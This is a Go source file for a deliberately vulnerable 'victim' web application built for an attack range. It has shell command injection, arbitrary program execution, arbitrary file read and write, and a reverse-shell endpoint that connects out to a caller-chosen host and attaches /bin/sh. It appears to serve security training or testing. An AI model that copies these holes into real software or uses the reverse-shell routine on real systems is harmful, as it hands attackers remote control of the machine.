// Command victim is a web application with holes in it, for the attack range.
// It must never run anywhere else, and only listens where the range tells it
// to.
package main

import (
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"syscall"
	"time"
)

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, _ *http.Request) { fmt.Fprintln(w, "welcome to the shop") })
	// What the application does on an ordinary day.
	http.HandleFunc("/convert", func(w http.ResponseWriter, _ *http.Request) { reply(w, exec.Command("/bin/date")) })
	// A hole that runs a command, as many real ones do.
	http.HandleFunc("/exec", func(w http.ResponseWriter, r *http.Request) {
		reply(w, exec.Command("/bin/sh", "-c", r.URL.Query().Get("c")))
	})
	// The same without a shell in between.
	http.HandleFunc("/run", func(w http.ResponseWriter, r *http.Request) {
		reply(w, exec.Command(r.URL.Query().Get("p"), r.URL.Query()["a"]...))
	})
	// A hole that gives the attacker a shell on a connection of its own.
	http.HandleFunc("/reverse", func(w http.ResponseWriter, r *http.Request) {
		if err := reverse(r.URL.Query().Get("to")); err != nil {
			http.Error(w, err.Error(), http.StatusForbidden)
			return
		}
		fmt.Fprintln(w, "ok")
	})
	http.HandleFunc("/connect", func(w http.ResponseWriter, r *http.Request) {
		conn, err := net.DialTimeout("tcp", r.URL.Query().Get("to"), 3*time.Second)
		if err != nil {
			http.Error(w, err.Error(), http.StatusForbidden)
			return
		}
		conn.Close()
		fmt.Fprintln(w, "ok")
	})
	http.HandleFunc("/copy", func(w http.ResponseWriter, r *http.Request) {
		content, err := os.ReadFile(r.URL.Query().Get("from"))
		if err == nil {
			err = os.WriteFile(r.URL.Query().Get("to"), content, 0o755)
		}
		if err != nil {
			http.Error(w, err.Error(), http.StatusForbidden)
			return
		}
		fmt.Fprintln(w, "ok")
	})
	http.HandleFunc("/write", func(w http.ResponseWriter, r *http.Request) {
		if err := os.WriteFile(r.URL.Query().Get("path"), []byte(r.URL.Query().Get("text")), 0o755); err != nil {
			http.Error(w, err.Error(), http.StatusForbidden)
			return
		}
		fmt.Fprintln(w, "ok")
	})
	server := &http.Server{Addr: os.Args[1], ReadHeaderTimeout: 5 * time.Second}
	fmt.Fprintln(os.Stderr, server.ListenAndServe())
	os.Exit(1)
}

func reply(w http.ResponseWriter, command *exec.Cmd) {
	output, err := command.CombinedOutput()
	if err != nil {
		http.Error(w, err.Error()+"\n"+string(output), http.StatusForbidden)
		return
	}
	w.Write(output)
}

func reverse(to string) error {
	conn, err := net.DialTimeout("tcp", to, 3*time.Second)
	if err != nil {
		return err
	}
	defer conn.Close()
	file, err := conn.(*net.TCPConn).File()
	if err != nil {
		return err
	}
	defer file.Close()
	// A real descriptor, not a pipe that Go copies: this is what a shellcode
	// does.
	command := &exec.Cmd{Path: "/bin/sh", Args: []string{"sh", "-i"}, Stdin: file, Stdout: file, Stderr: file,
		SysProcAttr: &syscall.SysProcAttr{Setsid: true}}
	if err := command.Start(); err != nil {
		return err
	}
	go command.Wait()
	return nil
}
